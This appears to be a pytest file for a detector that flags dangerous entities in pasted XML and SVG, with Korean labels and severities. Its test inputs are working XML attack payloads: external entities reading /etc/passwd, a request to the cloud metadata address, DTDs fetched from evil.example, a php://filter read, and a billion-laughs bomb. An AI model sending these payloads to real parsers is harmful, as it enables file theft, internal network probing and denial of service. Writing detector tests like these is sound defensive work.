"""붙여 넣은 XML과 SVG의 개체"""

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_text
from lab.xml_entity import look_entities


def xml(*rows, root="a", body=""):
    return f'<?xml version="1.0"?>\n<!DOCTYPE {root} [\n' + "\n".join(rows) + f"\n]>\n<{root}>{body}</{root}>"


BOMB = xml('<!ENTITY a0 "ha">', *(f'<!ENTITY a{n} "{f"&a{n - 1};" * 10}">' for n in range(1, 10)), body="&a9;")


@pytest.mark.parametrize("text, title, severity", [
    (xml('<!ENTITY x SYSTEM "file:///etc/passwd">', body="&x;"), "서버의 파일을 읽게 함", "높음"), (xml("<!ENTITY x SYSTEM 'http://169.254.169.254/latest/'>", body="&x;"), "서버가 내부 주소에 접속하게 함", "높음"),
    (xml('<!ENTITY % d PUBLIC "-//x" "https://evil.example/e.dtd"> %d;'), "서버가 바깥 주소에 접속하게 함", "높음"), (xml('<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=a.php">'), "서버가 특별한 주소를 열게 함", "높음"),
    (BOMB, "풀면 엄청나게 커지는 XML", "높음"), (xml('<!ENTITY a "&b;">', '<!ENTITY b "&a;">'), "풀면 엄청나게 커지는 XML", "높음"),
    ('<a xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></a>', "서버의 파일을 읽게 함", "중간"), ('<!DOCTYPE a SYSTEM "http://evil.example/a.dtd"><a/>', "서버가 바깥 주소에 접속하게 함", "중간"),
])
def test_found(text, title, severity):
    issue, = look_entities(text)
    assert (issue[1], issue[0]) == (title, severity)
    assert "<!ENTITY" not in text or tool_for_text(text) == "file_tool"


@pytest.mark.parametrize("text", ['<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg/>', xml('<!ENTITY nbsp "&#160;">', body="a&nbsp;b"), "<!DOCTYPE html><p>&amp;</p>", "", "<!ENTITY", '<!ENTITY x "' + "&x" * 5000])
def test_quiet(text):
    assert look_entities(text) == []


def test_paste(client):  # noqa: F811
    page = send(client, "/tools/file", text=xml('<!ENTITY x SYSTEM "file:///etc/passwd">', body="&x;")).text
    assert "서버의 파일을 읽게 함" in page and "sev-높음" in page and "살펴볼 파일을 골라" in send(client, "/tools/file", text=" ").text
